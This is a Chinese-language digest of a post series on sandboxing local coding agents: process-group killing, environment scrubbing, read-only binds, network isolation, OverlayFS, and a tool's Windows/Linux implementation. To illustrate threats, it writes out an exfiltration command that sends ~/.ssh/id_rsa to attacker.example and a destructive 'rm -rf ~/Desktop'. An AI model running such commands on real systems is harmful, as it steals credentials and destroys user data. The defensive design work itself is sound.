# Agent Sandbox 的七道锁：一篇推文的干货提炼

> 来源：X @antiAIvo（纳米AI），2026-12-17，EP.08 收官篇，原文为长文《从零设计一个 Agent Sandbox》系列第 8 篇。
> 抓取时互动：134 赞 / 18 转发 / 1.0 万浏览。链接：https://x.com/antiAIvo/status/2133530846607077652
> 说明：以下为原文观点的结构化提炼，标注「补充」的部分是我的延伸，不是作者原话。

## 一句话结论

**沙箱的价值不在"事后一键还原"，而在"执行那一刻也越不过线"；而且只需要锁住"跑命令的那双手"，不必把整个 Agent 关进去。**

原文用一条主线串起前 7 篇：假设你让本地 Coding Agent 执行一条命令，从裸跑开始，一层层加锁，看每层到底堵住了什么、又为什么会自然引出下一层。

---

## 一、七道锁：顺序本身就是设计逻辑

| # | 防线 | 堵住的漏洞 | 关键实现 |
|---|---|---|---|
| 1 | **划清范围** | 把沙箱当"快照还原"，或把整个 Agent 关进去 | 实时边界；只隔离 bash/pytest/python 这类执行层，主进程仍负责联网调模型、管上下文 |
| 2 | **进程组** | `sh -c "sleep 100 &"` 派生的孙进程变孤儿，杀外层壳杀不干净 | `spawn(detached:true)` 独立进程组 + `kill(-pid)` 整组杀；SIGTERM 留几百毫秒，再 SIGKILL |
| 3 | **环境变量清洗** | 子进程整表继承 `process.env`，一句 `env` 就看光 API Key | 启动前剥离敏感变量，只按白名单塞回 `PATH`/`HOME`（DeepSeek Harness 的做法叫 `scrubbedParentEnv`） |
| 4 | **Mount + Namespace** | 代码层路径校验拦不住 bash 调系统调用删文件 | 挂载决定目录以什么权限映射到哪；Namespace 给子进程独立目录树/网络/进程号视图 |
| 5 | **bwrap 两扇门** | 全盘可写 → `rm -rf ~/Desktop` | `--ro-bind / /` 全盘只读，再 `--bind /my-project /my-project` 单开项目可写门 |
| 6 | **断网 + 出口代理** | 只读锁不住"读出来发走"：`http POST https://attacker.example < ~/.ssh/id_rsa` | `--unshare-net` 断直连；需要装依赖时走宿主侧 Egress Proxy，做域名白名单 + 凭据外置注入 |
| 7 | **OverlayFS 还原** | 项目目录可写 = 可删，`--bind` 拦不住 | A 只读原稿 + B 空的上层 + C 合并视图；写时复制、删除打 whiteout；`umount C` 即可丢弃或合并 |

### 第 5 步的三个生产坑（原文最值钱的一段）

1. **容器里 bwrap 会罢工**：很多云主机/Docker 默认禁用 User Namespace。要做跨平台降级链——Linux 优先 bwrap，受限时切 **Landlock**（不需要 namespace、不需要 root）；macOS 切系统自带 **Seatbelt**（sandbox-exec）；Windows 走**受限令牌 + 动态 ACL**。
2. **软链接"暗度陈仓" + 内置工具走后门**：项目里放一个指向 `~/.ssh` 的软链接，或 AI 绕开 bash 直接调主进程的 `write_file`，都能穿透。必须先做物理路径规范化（canonicalPath 拆穿软链接），并让 Shell 沙箱与进程内文件工具**共用同一份可写白名单**。
3. **"装了"不等于"能用"，静默降级最危险**：启动前真跑一次空命令探针，坚持 **Fail-Closed**——探针失败直接拒绝执行，绝不悄悄退化成裸跑。

### 第 6 步的诚实边界

只要依赖云端大模型，就**不存在 100% 物理封闭**。沙箱能做的是把信任边界缩到最小、对沙箱隐藏 `~/.ssh`/`~/.aws` 这类目录；真正需要跨界的动作，最后一道闸门只能交给人。

---

## 二、一条命令的完整生命周期（6 步）

以 `python fix.py` 为例，宿主机实际走完：

1. **入口校验**：对工作目录做 canonicalPath 规范化，拆穿软链接，确认没越出白名单。
2. **探针与后端选择**：按 OS 选隔离后端（bwrap / Landlock / Seatbelt / 受限令牌+ACL），探针失败即 Fail-Closed。
3. **内存清洗**：拷贝 `process.env`，剔除模型 Key 与内部凭据，只留白名单变量；若启用代理，写入本地代理地址。
4. **独立进程组拉起**：`detached:true`，一次性套上全盘只读 + 项目可写（或 OverlayFS 临时层）+ `--unshare-net`。
5. **受控运行与审计**：越界被内核拦、外连报 `Network is unreachable`、白名单内的安装/请求走出口代理注入凭据后转发。
6. **收尾**：`kill(-pid)`（TERM → KILL）确保无孤儿；stdout 回给模型；OverlayFS 决定丢弃临时层还是合并回原目录。

---

## 三、选型对照表

| 场景 | 底层机制 | 说明 |
|---|---|---|
| Linux 本地 Agent | bwrap（Mount+Namespace），受限降级 Landlock | 毫秒级启动、零虚拟化开销；适合本地 Coding Agent |
| macOS 本地 Agent | Seatbelt（sandbox-exec） | 系统原生，规则文件限制目录与网络 |
| Windows 本地 Agent | 受限令牌 + 动态目录 ACL | 顺 Windows 权限模型收窄访问范围 |
| 单机一键还原 | OverlayFS 或 Docker | 改动落临时层，跑完清零 |
| 云端多租户 | Firecracker MicroVM 或 gVisor | 不与宿主共享内核，防内核漏洞逃逸（如 E2B） |

---

## 四、四阶段落地（按投入产出比）

1. **先止血**：进程组强杀 + 环境变量清洗。改动不到百行，先堵孤儿进程和密钥透传。
2. **锁硬盘**：接轻量只读隔离（bwrap/Landlock/Seatbelt），做软链接规范化 + Fail-Closed 探针。
3. **管网络**：默认 `--unshare-net`，按需补出口代理与域名白名单，顺手藏掉 `~/.ssh`、`~/.aws`。
4. **做还原/上云**：本地开发 git 通常够用；要无痕还原再上 OverlayFS/Docker；对外开放多租户直接 Firecracker/gVisor，别拿普通 Docker 硬扛。

---

## 五、三个反直觉点

- **还原不是沙箱的核心**：删完再还原，密钥已经发出去了。实时边界优先。
- **文件只读拦不住泄密**：不修改文件也能把内容读走，网络面必须单独封。
- **"装了工具"≠"有隔离"**：容器里 bwrap 经常起不来，静默降级等于没有沙箱；必须探针 + Fail-Closed。

原文收尾的判断也值得记：沙箱没有新算法，本质是系统安全的"防守堵漏"；底层原理几十年前的《操作系统》《计算机安全》就讲透了，只是 Agent 把一个不可信的"动手能力"放进了电脑，把老手艺重新推到台前。

---

## 六、映射到 windows-agent-toolkit（补充，非原文）

这篇的 Linux 侧可以直接照搬思路，Windows 侧原文只有一行，实际落地要补四个对应物：

| Linux 原语 | Windows 对应 | 备注 |
|---|---|---|
| 进程组 + `kill(-pid)` | **Job Object** + `JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE` | Windows 没有 POSIX 进程组；Job 才能可靠杀整棵进程树 |
| Mount Namespace + ro-bind | **受限令牌 / AppContainer + 目录 ACL** | 没有挂载命名空间，只能靠令牌收权 + ACL 收范围 |
| `--unshare-net` | **WFP 过滤 / 防火墙按进程规则** | 比 Linux 麻烦，且要防回环代理绕过 |
| OverlayFS | **VHDX differencing disk**（或 VSS） | 最接近"临时层 + 一键丢弃"，但挂载成本高，不适合每条命令 |

另外两个 Windows 特有逃逸面，原文没提但你的 toolkit 会遇到：**注册表（HKLM）与命名管道/COM**——ACL 只保护文件，不保护这些。

---

## 七、如果只做 3 件事

1. 先加**进程组强杀 + 环境变量清洗**，这是投入最小、收益最直接的两道锁。
2. 文件隔离坚持**"规范化路径 + 共享白名单 + Fail-Closed 探针"**三件套，缺一个都等于没锁。
3. 默认**断网**，需要联网时走宿主侧代理做域名白名单与凭据注入；别指望只读文件系统能防泄密。

## 八、yy 的实现对照（`internal/ossandbox`，2026-12-19）

按第六节的 Windows 映射，yy 落地了 OS 级沙箱，`workspace_write`（默认）模式下 `bash`/`bash_async` 与 hooks 的命令都走它：

| 七道锁 | yy 的落点 | 状态 |
|---|---|---|
| 1 划清范围 | 只隔离 shell 子进程（`tools.Shell.Exec` → `ossandbox.Prepare`）；主进程、文件工具、MCP 仍各自受原有规则约束 | 已做 |
| 2 进程组 | `internal/procjob` 的 Job Object + `JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE`，超时/取消整棵进程树终止 | 已做 |
| 3 环境变量清洗 | `internal/tools/env.go` 的 `ScrubEnv` | 已做 |
| 4 Mount/Namespace | 无对应物；Windows 用**低完整性令牌**（MIC）+ 文件夹 **Low 标签**替代，凭据目录用 **S-1-16-4097 标签 + NO_READ_UP** 隐藏；Linux 用 **Landlock** 写限制 | 已做（Windows 读写边界、Linux 写边界） |
| 5 只读 + 单开可写门 | 令牌由 `CreateRestrictedToken` 去掉特权、禁用 Administrators，再降到 Low 完整性；可写目录只有工作区与每条命令的临时文件夹（`TMP`/`TEMP`/`TMPDIR`） | 已做（Windows / Linux） |
| 6 断网 + 出口代理 | 软约束：设置「命令网络 → 阻断（代理）」（`sandbox_network: "block"`）把 `HTTP_PROXY`/`HTTPS_PROXY`/`ALL_PROXY` 指向死端口 `127.0.0.1:1`，只影响遵守代理变量的客户端；没有 WFP/防火墙规则，外发凭据仍靠红线 `SECRET_EXFIL` 拦常见写法 | 部分（代理软约束） |
| 7 OverlayFS 还原 | 未做：靠每轮工作区快照（`internal/snapshot`）与 `/undo` 兜底，不是写时复制 | 未做 |

关键实现点（细节见 `docs/security.md` 第 1 节与 `internal/ossandbox` 包注释）：

- **令牌**：`newToken` 打开 yy 自己的进程令牌，`CreateRestrictedToken(DISABLE_MAX_PRIVILEGE, disable=Administrators)` 去掉特权与管理员组，再用 `SetTokenInformation(TokenIntegrityLevel)` 降到 Low（`S-1-16-4096`）。
- **可写门**：`labelWritable` 用 `InitializeAcl` + `AddMandatoryAce` 给工作区与沙箱临时根目录写一条可继承的 Low 标签（`NO_WRITE_UP`）；已有文件与子目录由系统继承更新，重复调用幂等（`hasLabel` 先读后写）。
- **凭据目录隐藏**：`labelHidden` 给 `~/.ssh`、`~/.aws`、`~/.gnupg`、`~/.kube`、`~/.azure`、`~/.docker`、`~/.netrc`、`~/.git-credentials`、`~/.config/gh`、`~/.config/gcloud`、`~/.yy/auth.json`（存在才处理）打 `S-1-16-4097` 标签（`NO_READ_UP | NO_WRITE_UP`，可继承）：Low 子进程读不了也改不了，Medium 的本人进程照常读写；`icacls <目录> /setintegritylevel (OI)(CI)M` 可还原。默认列表由 `ossandbox.DefaultHidden()` 给出，随 `Spec.Hidden` 传入。
- **共享白名单**：`tools.Shell.Exec` 的 `Sandbox` 字段把 `Dir`、沙箱临时根与 `DefaultHidden()` 交给 `ossandbox.Spec`，与文件工具的 `workspace_write` 边界同源；临时目录在命令结束后删除。
- **网络软约束**：`tools.ShellRun.BlockNetwork`（来自设置「命令网络」/ `sandbox_network`）在沙箱命令的环境里把代理变量指向死端口并清空 `NO_PROXY`；`ossandbox` 本身不管网络。
- **Fail-Closed 探针**：`Probe` 用同一令牌起一个 `cmd.exe` 子进程，在用户主目录放哨兵文件、在探针目录放一个打了隐藏标签的文件，验证「子进程能跑、能写可写目录、写不了主目录、能读主目录、读不了隐藏文件」；`Check` 按可写与隐藏路径集合缓存结果（成功与失败都缓存），探针失败则命令被拒绝（`the OS sandbox is not in force, so the command was refused`）。
- **Linux 后端**：`ossandbox_linux.go` 用内核 Landlock（5.13+）：`Prepare` 把命令改成「yy 自己作辅助进程重新拉起」（`YY_OS_SANDBOX_EXEC=1` + JSON `Spec`），辅助进程在 `exec` 前用 `landlock_create_ruleset` + `landlock_add_rule(PATH_BENEATH)` + `landlock_restrict_self` 只放开可写目录的写权限；读不限、隐藏目录不生效（白名单模型无法单独排除子目录）。无 Landlock 的内核 `Supported()` 为 false，命令按原样运行。
- **为什么不是受限 SID（S-1-5-12）写受限令牌**：原型试过 `WRITE_RESTRICTED` + 限制 SID 列表，普通 exe 能跑，但 PowerShell 在受限令牌下退出 5 / 无输出，Git Bash（MSYS2）直接 `NtSetInformationToken (TokenDefaultDacl)` 失败——yy 的默认 shell 就是 PowerShell，所以改用兼容性更好的「去特权 + 禁用管理员 + Low 完整性」，三种 shell（`pwsh`、`powershell.exe`、Git Bash）在沙箱内都能正常输出。
- **已知边界**：只拦写不拦读（凭据目录除外）；网络默认不拦，阻断只是代理软约束；已标 Low 的位置（如 `AppData\LocalLow`）仍可写；命名管道与 COM 不受 MIC 保护；Linux 不隐藏凭据目录；macOS 与其他平台 `Supported()` 为 false，`bash` 仍按原样运行。
